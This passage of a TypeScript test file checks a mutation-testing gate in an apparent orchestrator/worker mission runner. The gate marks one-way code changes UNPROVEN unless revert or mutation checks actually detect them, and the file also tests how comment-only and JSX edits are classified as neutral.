  const slowTest = (count: number) => gtTest(count).replace("test('it holds', () => {", "test('it holds', () => {\n  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 600)")
  const BUDGET = 2000

  // F24.
  it('the mutation budget runs out after a real kill: the unsampled files rest on their revert mutant, DONE', { timeout: SLOW * 3 }, async () => {
    const files = manyFiles(4)
    files['test/m.test.js'] = slowTest(4)
    const transport = new ScriptedTransport({ orchestrator: plan(Object.keys(files)), worker: req => done(req, files) })
    const run = await runMission(repoWith({ 'package.json': PKG }), mission(), transport, { mutationBudgetMs: BUDGET })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(microOf(run)).toMatchObject({ budgetExhausted: true })
    expect(microOf(run)?.killed).toBeGreaterThanOrEqual(1)
    expect(microOf(run)?.tested).toBeGreaterThanOrEqual(1)
  })

  // F30.
  it('the mutation budget runs out before any mutant (0 tested, 0 real kills): UNPROVEN, never DONE on the revert alone', { timeout: SLOW * 2 }, async () => {
    const files = manyFiles(3)
    const transport = new ScriptedTransport({ orchestrator: plan(Object.keys(files)), worker: req => done(req, files) })
    const run = await runMission(repoWith({ 'package.json': PKG }), mission(), transport, { mutationBudgetMs: 1 })
    expect(run.result.status).toBe('FAILED')
    // INTEG-2 F34: verify_cmd is already `node --test`: the advice names the budget, not "make it a test runner".
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'untested', path: expect.stringMatching(/^src\/m\d\.js$/), ext: '.js', sites: 1, advice: 'faster-test' })
    expect(run.result.reason).not.toMatch(/make verify_cmd/)
  })

  // F30.
  it('a one_way JS logic change whose verify is a grep (the mutation gate waived, 0 mutants tested) is UNPROVEN, not DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE })
    const { run, transport } = await one(repo, ['src/fee.js'], { 'src/fee.js': FEE }, { verify: 'grep -q "n > 100" src/fee.js' })
    expect(run.result.status).not.toBe('DONE')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'untested', path: 'src/fee.js', ext: '.js', sites: 3, advice: 'make-test-runner' })
    expect(decisions(run)).not.toMatch(/ONE_WAY_DOOR T1: proven/)
    expect(gatefixes(transport)).toBeLessThanOrEqual(1)
  })

  // F32.
  it('`a > b` to `a > b // cmp` under a grep verify is not "neutral-only"', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/d.js': 'export const gt = (a, b) => a > b\n' })
    const { run } = await one(repo, ['src/d.js'], { 'src/d.js': 'export const gt = (a, b) => a > b // cmp\n' }, { verify: 'grep -q gt src/d.js' })
    expect(run.result.status).not.toBe('DONE')
    expect(decisions(run)).not.toMatch(/neutral-only/)
  })

  // F24.
  it('an unsampled file whose revert mutant no check detects is still UNPROVEN, "not sampled", never "make verify_cmd a test runner"', { timeout: SLOW * 2 }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/m0.js': 'export const f0 = n => n > 9\n', 'src/m1.js': 'export const f1 = n => n > 9\n' })
    const files: Files = { 'src/m0.js': gtFile(0), 'src/m1.js': gtFile(1), 'test/m.test.js': slowTest(1) }
    const transport = new ScriptedTransport({ orchestrator: plan(Object.keys(files)), worker: req => done(req, files) })
    const run = await runMission(repo, mission(), transport, { mutationBudgetMs: BUDGET })
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/m1.js', ext: '.js', sites: 1 })
    expect(run.result.reason).not.toMatch(/make verify_cmd/)
  })

  // F25.
  it('a logic change after a `//`-bearing regex literal is not "neutral-only"', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/redir.js': 'export const ok = (s, n) => /^https:\\/\\//.test(s) && n > 100\n' })
    const { run } = await one(repo, ['src/redir.js'], { 'src/redir.js': 'export const ok = (s, n) => /^https:\\/\\//.test(s) && n > 100 || n > 0\n' }, { verify: 'grep -q ok src/redir.js' })
    expect(run.result.status).not.toBe('DONE')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/redir.js' })
    expect(decisions(run)).not.toMatch(/neutral-only/)
  })

  const REFUND = "export const REFUND_URL = 'https://staging.example/refund'\n"
  const REFUND_NEXT = "export const REFUND_URL = 'https://prod.example/refund'\n"
  const okTest = nodeTest([], ['assert.equal(1, 1)'])

  // J9.
  it('the revert mutant runs the task-owned PR-*: verify_cmd ignores the file, PR-1 reads it, DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/refund.js': REFUND, 'test/ok.test.js': okTest })
    const { run } = await one(repo, ['src/refund.js'], { 'src/refund.js': REFUND_NEXT }, { pr: 'grep -q prod src/refund.js' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(decisions(run)).toMatch(/ONE_WAY_DOOR T1: proven/)
  })

  // J14.
  it('a wiring-mode no-site JS change whose revert survives is UNPROVEN (no refactor pass)', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/refund.js': REFUND, 'test/ok.test.js': okTest })
    const { run } = await one(repo, ['src/refund.js'], { 'src/refund.js': REFUND_NEXT }, { mode: 'wiring', verify: 'node --check src/refund.js' })
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/refund.js', ext: '.js', sites: 0 })
  })

  // J10.
  it('a manual_check PR-* the task owns is never executed as a command', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE })
    const transport = new ScriptedTransport({ orchestrator: plan(['src/fee.js', 'test/fee.test.js']), worker: req => done(req, { 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST }) })
    const run = await runMission(repo, missionOf(anchorOf(['OC-1'], [{ id: 'PR-1', type: 'manual_check', cmd: 'touch manual-ran && exit 1' }])), transport)
    expect(decisions(run)).toMatch(/ONE_WAY_DOOR T1: proven/)
    expect(run.result.reason ?? '').not.toMatch(/ONE_WAY_DOOR/)
    expect(existsSync(join(repo.root, 'manual-ran'))).toBe(false)
  })

  // J8.
  it('a revert check that times out is not a detection: UNPROVEN', { timeout: SLOW * 2 }, async () => {
    // On the base bytes the test hangs (an open interval), so the revert run can only time out.
    const hang = nodeTest(["import { readFileSync } from 'node:fs'"], ["if (readFileSync('src/refund.js', 'utf8').includes('staging')) setInterval(() => {}, 1000)"])
    const repo = repoWith({ 'package.json': PKG, 'src/refund.js': REFUND, 'test/hang.test.js': hang })
    const transport = new ScriptedTransport({ orchestrator: plan(['src/refund.js']), worker: req => done(req, { 'src/refund.js': REFUND_NEXT }) })
    const run = await runMission(repo, mission(), transport, { revertTimeoutMs: 4_000 })
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/refund.js' })
  })
})

// =============================================================================================
// INTEG-2: P0-3 r5 cleanup (F34, F35, F36, F37 plant survivors L3, L6, L7).

// INTEG-2 · P0-3 r5 cleanup.
describe('mutation-gate advice wording and neutral-change edge cases', () => {
  // F34.
  it('a test-runner verify_cmd that tested 0 mutants is never told to become a test runner', async () => {
    const idle = await judge({ files: [js('src/fee.js', 3, M(0, 0))], testRunner: true })
    expect(doorOf(detailOf(idle))).toEqual({ label: 'js', form: 'untested', path: 'src/fee.js', ext: '.js', sites: 3, advice: 'faster-test' })
    const none = await judge({ files: [js('src/fee.js', 3, M(0, 0))], testRunner: false })
    expect(doorOf(detailOf(none))).toMatchObject({ form: 'untested', path: 'src/fee.js', advice: 'make-test-runner' })
  })

  // F36.
  it('an unsampled file whose revert only a PR-* caught says so, never "PR-* passing"', async () => {
    const byPr = async () => ({ detected: true, by: 'PR-1' })
    const verdict = await judge({ files: [js('src/a.js'), js('src/m9.js', 2, M(0, 0))], revert: byPr, testRunner: true })
    expect(verdict).toMatchObject({ ok: false, code: 'ONE_WAY_DOOR_UNPROVEN' })
    const detail = verdict.ok ? '' : verdict.detail
    expect(doorOf(detail)).toEqual({ label: 'js', form: 'restore', path: 'src/m9.js', ext: '.js', sites: 2, caughtBy: 'PR-1', advice: 'move-assertion', dead: 0 })
    expect(detail).not.toMatch(/PR-\* passing/)
    // Nothing caught it: the "leaves ... passing" text stays.
    const missedAll = await judge({ files: [js('src/a.js'), js('src/m9.js', 2, M(0, 0))], revert: missed, testRunner: true })
    expect(doorOf(detailOf(missedAll))).toMatchObject({ form: 'restore', path: 'src/m9.js', caughtBy: null, advice: 'add-test-or-model' })
  })

  // F37 L3.
  it('the gate "ran" only on a real kill; a model-proven sibling with tested mutants and 0 kills does not count', async () => {
    const model = { id: 'B-1', tier: 'exhaustive', mutants: undefined, files: ['src/a.js'] }
    const verdict = await judge({ files: [js('src/a.js', 2, M(0, 2)), js('src/b.js', 2, M(0, 0))], models: [model], testRunner: true })
    expect(doorOf(detailOf(verdict))).toMatchObject({ form: 'untested', path: 'src/b.js', ext: '.js', sites: 2, advice: 'faster-test' })
    // With one real kill on the sibling the unsampled file rests on its revert mutant.
    expect((await judge({ files: [js('src/a.js', 2, M(1, 2)), js('src/b.js', 2, M(0, 0))], models: [model], testRunner: true })).ok).toBe(true)
  })

  const BEFORE = "export const A = () => <p>don't</p>\nexport const U = 'https://staging.example'\n"
  const AFTER = "export const A = () => <p>don't</p>\nexport const U = 'https://prod.example'\n"
  // F37 L6 / F35.
  it('the apostrophe-in-JSX string change is not neutral in .tsx, nor in a .js/.ts file holding JSX', () => {
    for (const path of ['src/v.tsx', 'src/v.jsx', 'src/v.js', 'src/v.ts', 'src/v.mjs']) expect([path, classifyOneWayFile({ path, deleted: false, before: BEFORE, after: AFTER, sites: 0 })]).toEqual([path, 'js'])
    // Plain JS (no JSX closing tag) keeps the comment-only rule, trailing comments included.
    expect(classifyOneWayFile({ path: 'src/a.js', deleted: false, before: 'const a = 1\n', after: '// why\nconst a = 1 /* c */\n', sites: 0 })).toBe('neutral')
  })

  // F37 L7 / F35.
  it('an indented whole-line comment is neutral; code after a closing */ is not a comment line', () => {
    const base = "export const A = () => <p>don't</p>\n"
    expect(classifyOneWayFile({ path: 'src/v.tsx', deleted: false, before: base, after: `    // note\n    /* c */\n${base}`, sites: 0 })).toBe('neutral')
    expect(classifyOneWayFile({ path: 'src/v.js', deleted: false, before: base, after: `  // note\n${base}`, sites: 0 })).toBe('neutral')
    const code = (u: string) => `${base}/* c */ const U = '${u}'\n`
    expect(classifyOneWayFile({ path: 'src/v.tsx', deleted: false, before: code('https://a'), after: code('https://b'), sites: 0 })).toBe('js')
  })
})
